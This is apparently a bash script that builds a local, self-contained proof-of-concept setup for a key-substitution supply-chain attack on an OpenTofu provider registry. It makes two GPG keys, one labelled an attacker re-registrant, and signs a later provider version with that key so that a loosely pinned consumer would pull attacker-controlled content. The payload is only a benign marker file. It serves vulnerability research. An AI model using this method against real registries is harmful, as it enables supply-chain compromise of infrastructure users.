#!/usr/bin/env bash
# Names-Are-Not-Keys OpenTofu key-substitution PoC -- local self-owned setup.
# Builds: local CA + TLS cert, two GPG keys (X=owner, Y=re-registrant),
# a dummy provider in two versions, per-version signed SHA256SUMS, and registry state.
set -euo pipefail

BASE=~/tofu-poc
CA=$BASE/ca
DIST=$BASE/registry/dist
GX=$BASE/gpg/X
GY=$BASE/gpg/Y
EV=$BASE/evidence
SRC=$BASE/provider-src

rm -rf "$BASE"
mkdir -p "$CA" "$DIST" "$GX" "$GY" "$EV" "$SRC" "$BASE/consumer" "$BASE/registry"
chmod 700 "$GX" "$GY"

echo "=== [1] Local CA + server cert for registry.nak.local ==="
openssl req -x509 -newkey rsa:2048 -nodes -keyout "$CA/ca.key" -out "$CA/ca.pem" \
  -days 3 -subj "/CN=NAK-PoC-Local-CA" 2>/dev/null
openssl req -newkey rsa:2048 -nodes -keyout "$CA/server.key" -out "$CA/server.csr" \
  -subj "/CN=registry.nak.local" 2>/dev/null
printf "subjectAltName=DNS:registry.nak.local\n" > "$CA/san.cnf"
openssl x509 -req -in "$CA/server.csr" -CA "$CA/ca.pem" -CAkey "$CA/ca.key" \
  -CAcreateserial -out "$CA/server.pem" -days 3 -extfile "$CA/san.cnf" 2>/dev/null
echo "  CA + cert created."

echo "=== [2] GPG keys X (owner) and Y (re-registrant) ==="
gen_key () {  # $1=GNUPGHOME  $2=name  $3=email
  cat > /tmp/k.batch <<EOF
%no-protection
Key-Type: RSA
Key-Length: 2048
Key-Usage: sign
Name-Real: $2
Name-Email: $3
Expire-Date: 0
%commit
EOF
  GNUPGHOME="$1" gpg --batch --gen-key /tmp/k.batch 2>/dev/null
  rm -f /tmp/k.batch
}
gen_key "$GX" "NAK Provider Owner X"    "ownerx@nak.local"
gen_key "$GY" "NAK Re-registrant Y"     "attacker-y@nak.local"

# export public keys + long key ids
GNUPGHOME="$GX" gpg --armor --export > "$DIST/X.pub.asc"
GNUPGHOME="$GY" gpg --armor --export > "$DIST/Y.pub.asc"
FPRX=$(GNUPGHOME="$GX" gpg --list-keys --with-colons | awk -F: '/^fpr:/{print $10; exit}')
FPRY=$(GNUPGHOME="$GY" gpg --list-keys --with-colons | awk -F: '/^fpr:/{print $10; exit}')
echo "${FPRX: -16}" > "$DIST/X.keyid"
echo "${FPRY: -16}" > "$DIST/Y.keyid"
echo "  X fpr=$FPRX  key_id=${FPRX: -16}"
echo "  Y fpr=$FPRY  key_id=${FPRY: -16}"
cp "$DIST/X.pub.asc" "$DIST/Y.pub.asc" "$DIST/X.keyid" "$DIST/Y.keyid" "$EV/"

echo "=== [3] Build provider zips (v1.0.0 = owner X, v1.0.1 = re-registrant Y) ==="
build_zip () {  # $1=version  $2=extra-marker-file-or-empty
  local ver="$1" ; local d="$SRC/v$ver" ; mkdir -p "$d"
  # dummy plugin binary (never executed during `tofu init`)
  printf '#!/bin/sh\necho "nak demo provider %s"\n' "$ver" > "$d/terraform-provider-demo_v$ver"
  chmod +x "$d/terraform-provider-demo_v$ver"
  if [ -n "$2" ]; then printf '%s\n' "$2" > "$d/$2"; fi
  local zip="terraform-provider-demo_${ver}_linux_amd64.zip"
  ( cd "$d" && zip -q "$DIST/$zip" ./* )
  # per-version SHA256SUMS listing the zip
  ( cd "$DIST" && sha256sum "$zip" > "SHA256SUMS_$ver" )
  # standalone shasum of the zip (for the registry download JSON `shasum` field)
  ( cd "$DIST" && sha256sum "$zip" | awk '{print $1}' > "$zip.sha256" )
}
build_zip "1.0.0" ""
build_zip "1.0.1" "OWNED-BY-Y.txt"    # benign marker proving attacker-controlled content reached consumer
echo "  built v1.0.0 and v1.0.1 zips."

echo "=== [4] Sign each version's SHA256SUMS (baseline: X signs 1.0.0, Y signs 1.0.1) ==="
GNUPGHOME="$GX" gpg --batch --yes --detach-sign --output "$DIST/SHA256SUMS_1.0.0.sig" "$DIST/SHA256SUMS_1.0.0"
GNUPGHOME="$GY" gpg --batch --yes --detach-sign --output "$DIST/SHA256SUMS_1.0.1.sig" "$DIST/SHA256SUMS_1.0.1"
echo "  signed."

echo "=== [5] Registry state -- BASELINE: only v1.0.0 published, signed by X ==="
cat > "$BASE/registry/registry_state.json" <<EOF
{ "versions": { "1.0.0": { "key": "X" } } }
EOF

echo "=== [6] Consumer tofu config pinned to the namespace ==="
cat > "$BASE/consumer/main.tf" <<'EOF'
terraform {
  required_providers {
    demo = {
      source  = "registry.nak.local/nak-corp/demo"
      version = ">= 1.0.0"
    }
  }
}
EOF

echo "DONE. FPRX=$FPRX FPRY=$FPRY"
